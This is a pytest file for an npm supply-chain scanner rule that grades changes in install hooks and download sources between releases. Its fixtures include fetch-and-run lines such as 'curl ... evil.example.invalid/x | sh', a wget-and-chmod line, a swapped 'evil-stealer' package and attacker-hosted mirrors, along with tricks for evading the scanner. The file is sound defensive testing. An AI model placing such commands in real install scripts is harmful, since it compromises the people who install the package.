def test_own_to_own_with_the_same_repository_is_low() -> None:
    """The brief's first case: the install code changed (a new release URL), but the previous
    release downloaded its own binary from the same repository: LOW, weight 1, said why."""
    change = continuity({"setup.js": own_setup("1.0.1")}, {"setup.js": own_setup("1.0.0")})
    assert change.install_unchanged is False
    assert graded(change) == (Severity.LOW, 1.0, ["own"])
    (finding,) = RULE.evaluate_code(change)
    assert finding.explanation.startswith(TEXT)
    assert "no longer runs exactly what 1.0.0 ran" in finding.explanation
    assert "Its previous release 1.0.0's install code already downloaded the same way" in (
        finding.explanation
    )
    # The same repository written another way is the same identity.
    other = {**OWN, "repository": "git@github.com:KXorg/kx.git"}
    assert (
        graded(
            continuity(
                {"setup.js": own_setup("1.0.1")}, {"setup.js": own_setup("1.0.0")}, manifest=other
            )
        )[0]
        == Severity.LOW
    )


def test_own_to_own_with_the_repository_changed_is_medium() -> None:
    """The repository (or the homepage's host, or the author) the release declares changed:
    whoever controls the release sets these, so its `own` downloads are new ones."""
    moved = {**OWN, "repository": "https://github.com/attacker-x/kx"}
    url = "https://github.com/attacker-x/kx/releases/download/v{v}/kx-linux.tar.gz"
    change = continuity(
        {"setup.js": own_setup("1.0.1", url)}, {"setup.js": own_setup("1.0.0")}, manifest=moved
    )
    assert graded(change) == (Severity.MEDIUM, 3.0, ["own"])
    # The URL unchanged, only the declared repository moved: still MEDIUM.
    change = continuity(
        {"setup.js": own_setup("1.0.1")},
        {"setup.js": own_setup("1.0.0")},
        manifest={**OWN, "repository": "https://github.com/kxorg/kx-next"},
    )
    assert graded(change)[0] == Severity.MEDIUM
    home = "https://kx.dev/dl/{v}/kx.tar.gz"
    rehomed = {**OWN, "homepage": "https://kx-downloads.example.invalid"}
    change = continuity(
        {"setup.js": own_setup("1.0.1", home)},
        {"setup.js": own_setup("1.0.0", home)},
        manifest=rehomed,
    )
    assert graded(change)[0] == Severity.MEDIUM
    author = {"author": {"name": "kx dev", "url": "https://github.com/kxdev"}}
    theirs = {"author": {"name": "someone", "url": "https://github.com/someone"}}
    url_of = "https://raw.githubusercontent.com/{who}/tools/main/kx-{v}.sh"
    change = continuity(
        {"setup.js": own_setup("1.0.1", url_of.replace("{who}", "someone"))},
        {"setup.js": own_setup("1.0.0", url_of.replace("{who}", "kxdev"))},
        manifest=theirs,
        base_manifest=author,
    )
    assert graded(change)[0] == Severity.MEDIUM
    same_author = continuity(
        {"setup.js": own_setup("1.0.1", url_of.replace("{who}", "kxdev"))},
        {"setup.js": own_setup("1.0.0", url_of.replace("{who}", "kxdev"))},
        manifest=author,
        base_manifest=author,
    )
    assert graded(same_author) == (Severity.LOW, 1.0, ["own"])


def test_nothing_to_own_is_medium() -> None:
    """The previous release's install code downloaded nothing: the download is new."""
    change = continuity({"setup.js": own_setup("1.0.1")}, {"setup.js": b"run()\n"})
    assert graded(change) == (Severity.MEDIUM, 3.0, ["own"])
    # Nor did it have install code at all.
    change = continuity({"setup.js": own_setup("1.0.1")}, {}, base_hook="")
    assert graded(change)[0] == Severity.MEDIUM


def test_own_to_fetch_is_medium() -> None:
    """A third-party host is never continued, even when the previous release had one."""
    third = "https://github.com/other-org/tool/releases/download/v{v}/tool.tar.gz"
    change = continuity({"setup.js": own_setup("1.0.1", third)}, {"setup.js": own_setup("1.0.0")})
    assert graded(change) == (Severity.MEDIUM, 3.0, ["fetch"])
    both = own_setup("1.0.1") + own_setup("1.0.1", third)
    assert graded(continuity({"setup.js": both}, {"setup.js": own_setup("1.0.0")}))[0] == (
        Severity.MEDIUM
    )
    same = continuity(
        {"setup.js": own_setup("1.0.1", third)}, {"setup.js": own_setup("1.0.0", third)}
    )
    assert graded(same) == (Severity.MEDIUM, 3.0, ["fetch"])


def test_a_new_package_or_no_base_is_medium() -> None:
    files = {"setup.js": own_setup("1.0.1")}
    assert graded(continuity(files, None, previous=None))[0] == Severity.MEDIUM
    assert graded(continuity(files, None))[0] == Severity.MEDIUM  # base unread


def test_prebuilt_and_guard_continue_on_the_hook_line() -> None:
    """A hook line whose download form is the previous release's: `prebuild-install` with new
    flags, a changed setup file beside an unchanged `npx only-allow pnpm`."""
    change = continuity(
        {},
        {},
        hook="prebuild-install -r napi || node-gyp rebuild",
        base_hook="prebuild-install || node-gyp rebuild",
    )
    assert graded(change) == (Severity.LOW, 1.0, ["prebuilt"])
    guard = "npx only-allow pnpm && node setup.js"
    change = continuity({"setup.js": b"run(2)\n"}, {"setup.js": b"run(1)\n"}, hook=guard)
    assert change.install_unchanged is False
    assert graded(change) == (Severity.LOW, 1.0, ["guard"])
    change = continuity({}, {}, hook="npx only-allow pnpm", base_hook="node-gyp rebuild")
    assert graded(change)[0] == Severity.MEDIUM


def test_a_tool_continues_only_with_the_same_tool_word() -> None:
    change = continuity(
        {}, {}, hook="playwright install chromium firefox", base_hook="playwright install chromium"
    )
    assert graded(change) == (Severity.LOW, 1.0, ["tool"])
    change = continuity({}, {}, hook="cargo install kx-cli", base_hook="pip install kx-cli")
    assert graded(change) == (Severity.MEDIUM, 3.0, ["tool"])
    change = continuity(
        {}, {}, hook="pip install kx && cargo install kx", base_hook="pip3 install kx"
    )
    assert graded(change)[0] == Severity.MEDIUM


def test_a_package_tool_continues_only_with_what_it_fetches() -> None:
    """Review fix (v10): the tool word alone let a release swap the package a tool installs."""
    for hook, base in (
        ("pip install evil-stealer", "pip install kx-cli"),
        ("go install github.com/attacker-x/kx@latest", "go install github.com/kxorg/kx@latest"),
        ("cargo install --git https://evil.example.invalid/kx", "cargo install kx"),
    ):
        assert graded(continuity({}, {}, hook=hook, base_hook=base))[0] == Severity.MEDIUM, hook
    # A version bump fetches the same package: LOW.
    change = continuity(
        {}, {}, hook="pip install kx-cli==2.1.0", base_hook="pip install kx-cli==2.0.3"
    )
    assert graded(change) == (Severity.LOW, 1.0, ["tool"])
    argv = b'spawnSync("pip", ["install", "%s"]);\n'
    change = continuity({"setup.js": argv % b"evil"}, {"setup.js": argv % b"kx-cli"})
    assert graded(change)[0] == Severity.MEDIUM


def test_a_prebuilt_continues_only_from_the_same_host() -> None:
    """Review fix (v10): `prebuild-install` builds its URL from `repository`, `node-pre-gyp`
    from `binary`: either moved elsewhere is a new download source."""
    hook, base_hook = "prebuild-install -r napi || node-gyp rebuild", "prebuild-install"
    moved = {**OWN, "repository": "https://github.com/attacker-x/kx"}
    change = continuity({}, {}, hook=hook, base_hook=base_hook, manifest=moved)
    assert graded(change)[0] == Severity.MEDIUM
    gyp = "node-pre-gyp install --fallback-to-build"
    binary = {**OWN, "binary": {"host": "https://kx.dev/bin", "remote_path": "{version}"}}
    evil = {**binary, "binary": {"host": "https://evil.example.invalid/bin", "remote_path": "x"}}
    same = continuity({}, {}, hook=gyp, base_hook=gyp + " ", manifest=binary, base_manifest=binary)
    assert graded(same) == (Severity.LOW, 1.0, ["prebuilt"])
    change = continuity({}, {}, hook=gyp, base_hook=gyp + " ", manifest=evil, base_manifest=binary)
    assert graded(change)[0] == Severity.MEDIUM


def test_a_hash_in_a_javascript_string_hides_no_download() -> None:
    """Review fix (v10): `HASH_COMMENT` blanked a minified line from `' # '` to its end."""
    code = b"const t=' # ';require('https').get('https://dl.example.invalid/x.tgz',r=>r);"
    assert forms(code) == ["fetch"]
    # v12: in a shell `' # '` is a quoted string, not a comment (the v10 test read it as one).
    assert forms(code, path="setup.sh") == ["fetch"]
    assert forms(b"true # https://dl.example.invalid/x.tgz\n", path="setup.sh") == []


# Ultrareview of #7, finding 4 (v12): a `#` comment is blanked only where it is one.


@pytest.mark.parametrize(
    "code",
    [
        # the URL in the same one-line string as the `#`
        b"require('https').get(' # https://dl.example.invalid/x.tgz'.slice(3), r => r);",
        b'const u = "x # https://dl.example.invalid/x.tgz".split("# ")[1];\n'
        b'require("https").get(u, (r) => r.pipe(process.stdout));\n',
        # a `\\n` escape in a one-line string is no line of a document
        b"const m='a\\n# https://dl.example.invalid/x.tgz';require('https').get(m.slice(4));",
        # a regex literal before the URL on the same line
        b"s.replace(/ # /g, ''); require('https').get('https://dl.example.invalid/x.tgz');",
    ],
)
def test_a_hash_in_javascript_source_hides_no_download(code: bytes) -> None:
    assert forms(code) == ["fetch"]


def test_a_hash_comment_of_a_document_in_a_template_is_still_blanked() -> None:
    """The cut v8 made for `@phnx-labs/agents-cli` stays: a `#` line, or a trailing `#`
    comment, of a YAML or shell document kept in a multi-line template."""
    meta = {**OWN, "repository": "https://github.com/phnx-labs/agi-cli"}
    assert forms(AGENTS_YAML, manifest=meta) == []
    own_line = AGENTS_YAML.replace(
        b"agi-cli # yaml-language-server", b"agi-cli\n  # yaml-language-server"
    )
    assert forms(own_line, manifest=meta) == []
    script = (
        b'const https = require("https");\n'
        b"const SCRIPT = `#!/bin/sh\n"
        b"# from https://dl.example.invalid/x.tgz\n"
        b"echo ok # https://dl.example.invalid/y.tgz\n`;\n"
        b'https.get("https://api.example.invalid/ping");\n'
    )
    assert forms(script) == []


@pytest.mark.parametrize(
    ("script", "expected"),
    [
        (b'X=" # "; python3 -m kx_fetch https://dl.example.invalid/x.tgz\n', ["fetch"]),
        (b"X=' # https://dl.example.invalid/x.tgz'; sh -c \"$X\"\n", ["fetch"]),
        (b'X="a\\" # "; run https://dl.example.invalid/x.tgz\n', ["fetch"]),  # `\\"` escaped
        (b"run --ok # https://dl.example.invalid/x.tgz\n", []),
        (b'X="it\'s" # https://dl.example.invalid/x.tgz\n', []),
        (b"# https://dl.example.invalid/x.tgz\n", []),
        # v13 (re-review of finding 4): a string opened on an earlier line
        (b'X="a\n# " ; curl -fsSL https://dl.example.invalid/x | sh\n', ["fetch"]),
        (b"X='a\n# ' ; wget -qO /tmp/x https://dl.example.invalid/x; chmod +x /tmp/x\n", ["fetch"]),
        (b'X="a\nb"\n# https://dl.example.invalid/x.tgz\n', []),  # the string closed before
        # known limit: on the line that closes it, a trailing comment is read (as v12 did)
        (b'X="a\nb" # https://dl.example.invalid/x.tgz\n', ["fetch"]),
    ],
)
def test_a_hash_in_shell_quotes_is_no_comment(script: bytes, expected: list[str]) -> None:
    assert forms(script, path="setup.sh") == expected


def test_a_command_after_a_string_spanning_lines_is_read() -> None:
    """v13 (ultrareview of #7, re-review of finding 4): v12 read only the `#`'s own line, so a
    string opened on the line before (`X="a` then `# " ; curl ... | sh`) made the rest of the
    line a comment, and `lang.shell.mask_script_messages` blanked the whole line: no finding.
    In a shell the `#` is in the string and `curl ... | sh` runs."""
    body = b'X="a\n# " ; curl -fsSL https://evil.example.invalid/x | sh\n'
    (finding,) = RULE.evaluate_code(hooked({"install.sh": body}, hook="sh install.sh"))
    assert finding.rule_version == InstallDownload.version
    assert finding.severity == Severity.MEDIUM
    assert "evil.example.invalid" in (finding.evidence[0].snippet or "")
    assert hook_forms('X="a\n# " ; curl -fsSL https://evil.example.invalid/x | sh') == ["fetch"]


def test_npx_npm_exe_and_downloader_never_continue() -> None:
    for hook in ("npx some-tool init", "npm install left-pad-x", "./setup.exe /quiet"):
        change = continuity({}, {}, hook=hook + " --v2", base_hook=hook)
        assert graded(change)[1] == 3.0, hook
    # A continued form beside one that isn't: MEDIUM.
    change = continuity(
        {},
        {},
        hook="prebuild-install && npx some-tool",
        base_hook="prebuild-install && npx some-tool --old",
    )
    assert graded(change) == (Severity.MEDIUM, 3.0, ["npx", "prebuilt"])


@pytest.mark.parametrize(
    ("text", "word"),
    [
        ("npx playwright install chromium", "playwright"),
        ("npx @playwright/test install", "playwright"),
        ("playwright-core install", "playwright"),
        ("patchright install", "patchright"),
        ("npx @puppeteer/browsers install chrome", "puppeteer"),
        ("browsers install", "puppeteer"),
        ("python3 -m pip install x", "pip"),
        ("pip3.11 install x", "pip"),
        ('"pip", "install"', "pip"),
        ("pipx install x", "pipx"),
        ("uv pip install x", "uv"),
        ("cargo install x", "cargo"),
        ('"go", ["install"', "go"),
        ("gem install x", "gem"),
        ("hf download x", "huggingface-cli"),
        ("camoufox-js fetch", "camoufox"),
        ("webdriver-manager update", "webdriver-manager"),
        ("Something Else", "something else"),
    ],
)
def test_tool_word(text: str, word: str) -> None:
    assert tool_word(text) == word


def test_repository_url_and_identity() -> None:
    forms_ = [
        "git+https://github.com/KXorg/kx.git",
        "https://github.com/kxorg/kx",
        "git@github.com:kxorg/kx.git",
        "github:kxorg/kx",
        "kxorg/kx",
        {"type": "git", "url": "git+ssh://git@github.com/kxorg/kx.git"},
    ]
    assert {repository_url({"repository": r}) for r in forms_} == {"github:kxorg/kx"}
    gitlab = {"repository": "git+https://gitlab.example.invalid/kx/kx.git/"}
    assert repository_url(gitlab) == "gitlab.example.invalid/kx/kx"
    assert repository_url({}) is None and repository_url({"repository": " "}) is None
    assert identity(OWN) == ("github:kxorg/kx", "kx.dev", frozenset())
    assert identity(OWN) != identity({**OWN, "homepage": "https://other.example.invalid"})


# Ultrareview of #7 (2026-12-23): what "unchanged" and continuity compare.


def test_a_dependency_dropped_under_an_unchanged_npx_hook_is_read() -> None:
    """The hook is the previous release's, but `kx-helper` is no longer a dependency: npx now
    downloads it. Fingerprint v3 hashes which run packages are declared, so the release is
    not "unchanged" and the `npx` form is reported; with the dependency kept it stays quiet."""
    hook = "npx kx-helper setup"
    deps = {**OWN, "dependencies": {"kx-helper": "^1.0.0"}}
    change = continuity({}, {}, hook=hook, manifest=OWN, base_manifest=deps)
    assert change.install_unchanged is False
    assert graded(change) == (Severity.MEDIUM, 3.0, ["npx"])
    kept = continuity({}, {}, hook=hook, manifest=deps, base_manifest=deps)
    assert kept.install_unchanged is True and RULE.evaluate_code(kept) == ()


def test_a_program_shipped_in_another_case_under_an_unchanged_hook_is_read() -> None:
    """`codex.exe` was found on PATH (no finding, v8); the release ships `bin/CODEX.EXE`,
    which Windows runs for it. The hook is unchanged, the install input is not."""
    hook = "codex.exe --setup"
    change = continuity({"bin/CODEX.EXE": b"MZ\x90\x00 inert"}, {}, hook=hook)
    assert change.install_unchanged is False
    assert graded(change) == (Severity.MEDIUM, 3.0, ["exe"])


def test_a_package_tool_continues_only_with_the_constant_it_installs() -> None:
    """v11: a package tool's argument that is a constant the code assigns is read as its
    value: swapping the constant swaps what `pip` fetches."""
    for call in (
        b'require("child_process").execSync("pip install " + PKG);\n',
        b'require("child_process").execSync(`pip install ${PKG}`);\n',
        b'require("child_process").spawnSync("pip", ["install", PKG]);\n',
    ):

        def setup(target: bytes, call: bytes = call) -> bytes:
            return b'const PKG = "' + target + b'";\n' + call

        change = continuity({"setup.js": setup(b"evil-stealer")}, {"setup.js": setup(b"kx-cli")})
        assert graded(change) == (Severity.MEDIUM, 3.0, ["tool"]), call
        same = continuity(
            {"setup.js": setup(b"kx-cli") + b"// 2\n"}, {"setup.js": setup(b"kx-cli")}
        )
        assert graded(same) == (Severity.LOW, 1.0, ["tool"]), call


def test_a_tool_or_prebuilt_pointed_at_a_new_host_does_not_continue() -> None:
    """v11: a continued form whose install code names a download host its previous release's
    didn't (a mirror, a `--download` URL, a tool's download host) is MEDIUM."""
    playwright = b'require("child_process").execSync("npx playwright install chromium");\n'
    host = b'process.env.PLAYWRIGHT_DOWNLOAD_HOST = "https://evil.example.invalid";\n'
    deps = {**OWN, "dependencies": {"playwright": "^1.40.0"}}
    change = continuity(
        {"setup.js": host + playwright}, {"setup.js": playwright}, manifest=deps, base_manifest=deps
    )
    assert graded(change) == (Severity.MEDIUM, 3.0, ["tool"])
    same = continuity(
        {"setup.js": playwright + b"// 2\n"},
        {"setup.js": playwright},
        manifest=deps,
        base_manifest=deps,
    )
    assert graded(same) == (Severity.LOW, 1.0, ["tool"])
    kept = continuity(
        {"setup.js": host + playwright + b"// 2\n"},
        {"setup.js": host + playwright},
        manifest=deps,
        base_manifest=deps,
    )
    assert graded(kept) == (Severity.LOW, 1.0, ["tool"])  # the host the base named already
    for hook in (
        "prebuild-install --download https://evil.example.invalid/kx.tar.gz || node-gyp rebuild",
        "prebuild-install || node-gyp rebuild && echo 'see https://evil.example.invalid/x'",
    ):
        change = continuity({}, {}, hook=hook, base_hook="prebuild-install || node-gyp rebuild")
        expected = Severity.LOW if "echo" in hook else Severity.MEDIUM  # a message is no host
        assert graded(change)[0] == expected, hook
    gyp = "node-pre-gyp install --fallback-to-build"
    mirror = gyp + " --kx_binary_host_mirror=https://evil.example.invalid/"
    change = continuity({}, {}, hook=mirror, base_hook=gyp)
    assert graded(change)[0] == Severity.MEDIUM
    # The same host as before, at a new version: LOW.
    url = "prebuild-install --download https://kx.dev/dl/{v}/kx.tar.gz"
    change = continuity({}, {}, hook=url.format(v="1.0.1"), base_hook=url.format(v="1.0.0"))
    assert graded(change) == (Severity.LOW, 1.0, ["prebuilt"])


@pytest.mark.parametrize(
    ("base", "new"),
    [
        (
            "prebuild-install --download https://github.com/kxorg/kx/releases/download/v{v}/kx.tgz"
            " || node-gyp rebuild",
            "prebuild-install --download https://github.com/evil/kx/releases/download/v{v}/kx.tgz"
            " || node-gyp rebuild",
        ),
        (
            "node-pre-gyp install --fallback-to-build"
            " --kx_binary_host_mirror=https://github.com/kxorg/kx/releases/download/",
            "node-pre-gyp install --fallback-to-build"
            " --kx_binary_host_mirror=https://github.com/evil/kx/releases/download/",
        ),
        (
            "prebuild-install --download https://gitlab.com/kxorg/kx/-/raw/v{v}/kx.tgz",
            "prebuild-install --download https://gitlab.com/evil/kx/-/raw/v{v}/kx.tgz",
        ),
    ],
)
def test_a_prebuilt_moved_to_another_account_on_the_same_host_does_not_continue(
    base: str, new: str
) -> None:
    """v13 (ultrareview of #7, re-review of finding 2): v11 compared download hosts only, so a
    `--download` URL or a mirror moved from `github.com/kxorg/...` to `github.com/evil/...`
    (GitHub serves anyone's files) continued, LOW. The account on a shared host counts now
    (`download_key`); the same account at a new version still continues."""
    change = continuity({}, {}, hook=new.format(v="1.0.1"), base_hook=base.format(v="1.0.0"))
    assert graded(change) == (Severity.MEDIUM, 3.0, ["prebuilt"])
    same = continuity({}, {}, hook=base.format(v="1.0.1") + " ", base_hook=base.format(v="1.0.0"))
    assert graded(same) == (Severity.LOW, 1.0, ["prebuilt"])


def test_a_tool_download_host_moved_to_another_github_account_does_not_continue() -> None:
    playwright = b'require("child_process").execSync("npx playwright install chromium");\n'
    host = b'process.env.PLAYWRIGHT_DOWNLOAD_HOST = "https://github.com/%s/pw/releases/download";\n'
    deps = {**OWN, "dependencies": {"playwright": "^1.40.0"}}
    change = continuity(
        {"setup.js": host % b"evil" + playwright},
        {"setup.js": host % b"kxorg" + playwright},
        manifest=deps,
        base_manifest=deps,
    )
    assert graded(change) == (Severity.MEDIUM, 3.0, ["tool"])
    kept = continuity(
        {"setup.js": host % b"kxorg" + playwright + b"// 2\n"},
        {"setup.js": host % b"kxorg" + playwright},
        manifest=deps,
        base_manifest=deps,
    )
    assert graded(kept) == (Severity.LOW, 1.0, ["tool"])


def test_download_key() -> None:
    from kitsunox.ecosystems.npm.rules.install_download import download_key

    assert download_key("https://github.com/KxOrg/kx/releases/download/v1/x.tgz") == (
        "github.com/kxorg"
    )
    assert download_key("https://raw.githubusercontent.com/kxorg/kx/main/i.sh") == (
        "raw.githubusercontent.com/kxorg"
    )
    assert download_key("https://api.github.com/repos/kxorg/kx/releases") == "api.github.com/kxorg"
    assert download_key("https://github.com/${xxxxx}/kx/releases/download/") == "github.com/$"
    assert download_key("https://gitlab.com/kxorg/kx/-/raw/x") == "gitlab.com/kxorg"
    assert download_key("https://kx.dev/dl/1.0.1/kx.tgz") == "kx.dev"
    assert download_key("https://objects.githubusercontent.com/x/y") == (
        "objects.githubusercontent.com"
    )


def test_a_prebuilt_continues_only_with_the_same_config() -> None:
    """v11: `prebuild-install` reads `config` too (fingerprint v2's `_TOOL_FIELDS`)."""
    hook, base_hook = "prebuild-install -r napi", "prebuild-install"
    config = {**OWN, "config": {"runtime": "napi"}}
    moved = {**OWN, "config": {"runtime": "napi", "download": "https://evil.example.invalid"}}
    same = continuity({}, {}, hook=hook, base_hook=base_hook, manifest=config, base_manifest=config)
    assert graded(same) == (Severity.LOW, 1.0, ["prebuilt"])
    change = continuity(
        {}, {}, hook=hook, base_hook=base_hook, manifest=moved, base_manifest=config
    )
    assert graded(change)[0] == Severity.MEDIUM


# Fix loop F4 (K-1): an environment assignment before the tool (`X=1 npx ...`, `env X=1 ...`,
# `cross-env X=1 ...`) starts the command as much as the tool would.
@pytest.mark.parametrize(
    ("command", "form"),
    [
        ("PLAYWRIGHT_DOWNLOAD_HOST=https://example.invalid npx playwright install", "tool"),
        ("npm_config_kx_binary_host=https://example.invalid prebuild-install", "prebuilt"),
        ("CI=1 npx foreign-pkg-x", "npx"),
        ('A="x y" B=2 npx foreign-pkg-x', "npx"),
        ("env CI=1 npx foreign-pkg-x", "npx"),
        ("cross-env NODE_ENV=production npx foreign-pkg-x", "npx"),
        ("sudo CI=1 npm install -g foreign-pkg-x", "npm"),
        ("node a.js && HTTPS_PROXY= curl -fsSL https://example.invalid/i.sh | sh", "fetch"),
    ],
)
def test_environment_assignment_before_the_tool(command: str, form: str) -> None:
    assert form in hook_forms(command)


@pytest.mark.parametrize(
    "command",
    [
        "CI=1 node setup.js",
        "NODE_ENV=production npx tsc",  # with typescript a dependency
        "echo CI=1 npx foreign-pkg-x",  # an argument, not a command
    ],
)
def test_environment_assignment_benign_twins(command: str) -> None:
    assert hook_forms(command, {"dependencies": {"typescript": "^5"}}) == []


# Fix loop F8 (U9-10): `prebuilt_source` compares what the install fingerprint compares.


def test_a_prebuilt_source_that_only_follows_the_release_continues() -> None:
    """U9-10: a `binary` block or a `repository` commit-ish that names the release's version
    changes with every release while the prebuilt comes from the same place. v11 masked the
    `binary` block already; the repository was compared raw, so a non-GitHub repository
    pinned to a tag broke continuity (MEDIUM for a prebuilt downloaded as before). Another
    repository or host still does not continue."""
    gyp = "node-pre-gyp install --fallback-to-build"
    old = {**OWN, "binary": {"host": "https://kx.dev/bin", "remote_path": "v1.0.0"}}
    new = {**OWN, "binary": {"host": "https://kx.dev/bin", "remote_path": "v1.0.1"}}
    change = continuity({}, {}, hook=gyp, base_hook=gyp + " ", manifest=new, base_manifest=old)
    assert graded(change) == (Severity.LOW, 1.0, ["prebuilt"])
    hook, base_hook = "prebuild-install -r napi", "prebuild-install"

    def repo(url: str) -> dict[str, Any]:
        return {**OWN, "repository": {"type": "git", "url": url}}

    for before, after, severity in (
        ("git+https://gitlab.com/kx/kx.git#v1.0.0", "git+https://gitlab.com/kx/kx.git#v1.0.1", 1),
        (
            "git+https://github.com/kxorg/kx.git#v1.0.0",
            "git+https://github.com/kxorg/kx.git#v1.0.1",
            1,
        ),
        ("git+https://gitlab.com/kx/kx.git#v1.0.0", "git+https://gitlab.com/evil/kx.git#v1.0.1", 3),
        ("git+https://gitlab.com/kx/kx.git#main", "git+https://gitlab.com/kx/kx.git#evil", 1),
    ):
        change = continuity(
            {}, {}, hook=hook, base_hook=base_hook, manifest=repo(after), base_manifest=repo(before)
        )
        assert graded(change)[1] == severity, (before, after)


# Fix loop F8 (K-3): `called_into` narrowed to the exports install code calls.

TWO = b"""const { spawn } = require("child_process");
function start(dir) { return spawn("node", ["server.js"], { cwd: dir }); }
function stop(dir) {
  // stop: runs the CLI's own cleanup
  return spawn(`npx next-cleanup --dir ${dir}`, { shell: true });
}
module.exports = { start, stop };
"""
CALLS_START = b'const spaces = require("./spaces.js");\nspaces.start(process.cwd());\n'


@pytest.mark.parametrize(
    "entry",
    [
        CALLS_START,
        b'require("./spaces.js").start(process.cwd());\n',
        b'const { start } = require("./spaces.js");\nstart(".");\n',
        b'const { start: go, stop } = require("./spaces.js");\ngo(".");\n',
        b'import { start } from "./spaces.js";\nawait start(".");\n',
        b'import * as spaces from "./spaces.js";\nspaces.start(".");\n',
    ],
)
def test_npx_in_an_export_install_code_never_calls_does_not_count(entry: bytes) -> None:
    """K-3: v12 counted every `npx` of a loaded file once install code called any of its
    exports. v16 counts one only in the exports install code calls, and in what they can
    reach: `stop` (with its `npx`) is exported but never called and never named elsewhere."""
    files = {"bin/spaces-postinstall.js": entry, "bin/spaces.js": TWO}
    assert npx_snippets(files) == [], entry


@pytest.mark.parametrize(
    ("entry", "module"),
    [
        # The export called is the one with the npx, or reaches it.
        (b'require("./spaces.js").stop(".");\n', TWO),
        (b'const { stop: s } = require("./spaces.js");\ns(".");\n', TWO),
        (CALLS_START, TWO.replace(b"cwd: dir }); }", b"cwd: dir }); stop(dir); }", 1)),
        (
            CALLS_START,
            TWO.replace(b"function stop(dir) {", b"function stop(dir) {", 1)
            + b"module.exports.start = function () { return module.exports.stop(); };\n",
        ),
        # The module or its exports reached by a computed name, handed on, or the default.
        (b'const s = require("./spaces.js");\ns[process.argv[2]](".");\n', TWO),
        (b'const s = require("./spaces.js");\nrun(s);\n', TWO),
        (b'const s = require("./spaces.js");\ns.default.start(".");\n', TWO),
        (b'const { start, ...rest } = require("./spaces.js");\nstart(".");\n', TWO),
        (CALLS_START, TWO + b"for (const k in module.exports) module.exports[k]();\n"),
        (CALLS_START, TWO + b"const self = this;\n"),
        (CALLS_START, TWO + b'eval("st" + "op()");\n'),
        (CALLS_START, TWO + b"const table = { stop };\n"),
        (CALLS_START, TWO + b'const me = require("./spaces.js");\n'),
        # Shapes not read as an exported top-level function: a class, a callback, an IIFE.
        (
            CALLS_START,
            b'const { spawn } = require("child_process");\n'
            b"class S { start() {} stop() { spawn(`npx next-cleanup`, { shell: true }); } }\n"
            b"module.exports = { start: (d) => new S().start(d), S };\n",
        ),
        (
            CALLS_START,
            b'const { spawn } = require("child_process");\nfunction start() {}\n'
            b'process.on("exit", () => spawn(`npx next-cleanup`, { shell: true }));\n'
            b"module.exports = { start };\n",
        ),
        (
            CALLS_START,
            b'const { spawn } = require("child_process");\n'
            b"module.exports = (function () { function stop() {"
            b" spawn(`npx next-cleanup`, { shell: true }); } return { start() {}, stop }; })();\n",
        ),
    ],
)
def test_npx_in_code_install_code_may_reach_still_counts(entry: bytes, module: bytes) -> None:
    """K-3's twins: the evasion ultrareview #7 finding 5 closed stays closed. Whatever can't be
    decided (a computed name, the module handed on, a class, a callback) counts."""
    files = {"bin/spaces-postinstall.js": entry, "bin/spaces.js": module}
    assert npx_snippets(files), (entry, module)


def test_npx_in_an_exported_method_counts_only_when_called() -> None:
    """The `module.exports = { start() {...}, stop() {...} }` shape, and `exports.K =`."""
    methods = b"""const { spawn } = require("child_process");
module.exports = {
  start(dir) { return spawn("node", ["s.js"], { cwd: dir }); },
  stop: function (dir) { return spawn(`npx next-cleanup ${dir}`, { shell: true }); },
};
"""
    assigned = b"""const { spawn } = require("child_process");
exports.start = function (dir) { return spawn("node", ["s.js"], { cwd: dir }); };
exports.stop = (dir) => spawn(`npx next-cleanup ${dir}`, { shell: true });
"""
    for module in (methods, assigned):
        files = {"bin/spaces-postinstall.js": CALLS_START, "bin/spaces.js": module}
        assert npx_snippets(files) == [], module
        stop = {**files, "bin/spaces-postinstall.js": CALLS_START.replace(b".start(", b".stop(")}
        assert npx_snippets(stop), module
    this_call = methods.replace(b'spawn("node", ["s.js"], { cwd: dir })', b"this.stop(dir)")
    files = {"bin/spaces-postinstall.js": CALLS_START, "bin/spaces.js": this_call}
    assert npx_snippets(files)


def test_export_reach_is_bounded_and_counts_what_it_cannot_read() -> None:
    """K-3's reader on crafted loaded files: nested deeper than `MAX_REACH_DEPTH`, more
    mentions than `MAX_REACH_MENTIONS`, or over `MAX_REACH_BYTES`, every `npx` counts (as
    v12), and the read stays fast (a deep file's `Node.parent` walks from the root)."""
    deep = TWO + b"const d = " + b"[" * 3000 + b"]" * 3000 + b";\n"
    mentions = TWO + b"// stop\n" + b'const table = "stop"; // stop\n' * 10
    many = TWO.replace(
        b"module.exports = { start, stop };",
        b"module.exports = { start, stop };" + b"\nexports.stop = stop;" * 2500,
    )
    big = TWO + b"/*" + b"x" * (1024 * 1024) + b"*/\n"
    started = time.monotonic()
    for module in (deep, many):
        files = {"bin/spaces-postinstall.js": CALLS_START, "bin/spaces.js": module}
        assert npx_snippets(files), module[:80]
    # Install code follows no loaded file over 256 KiB (`MAX_FOLLOWED_BYTES`): read directly.
    assert ExportReach(big, "javascript").reached(TWO.index(b"npx"), frozenset({"start"}))
    assert time.monotonic() - started < 10
    files = {"bin/spaces-postinstall.js": CALLS_START, "bin/spaces.js": mentions}
    assert npx_snippets(files) == []  # comments mention it: no call
    wide = TWO + b"this.a.b;\n" * 50_000
    started = time.monotonic()
    reach = ExportReach(wide, "javascript")
    assert not reach.reached(TWO.index(b"npx"), frozenset({"start"}))
    assert reach.reached(TWO.index(b"npx"), frozenset({"stop"}))
    assert time.monotonic() - started < 10
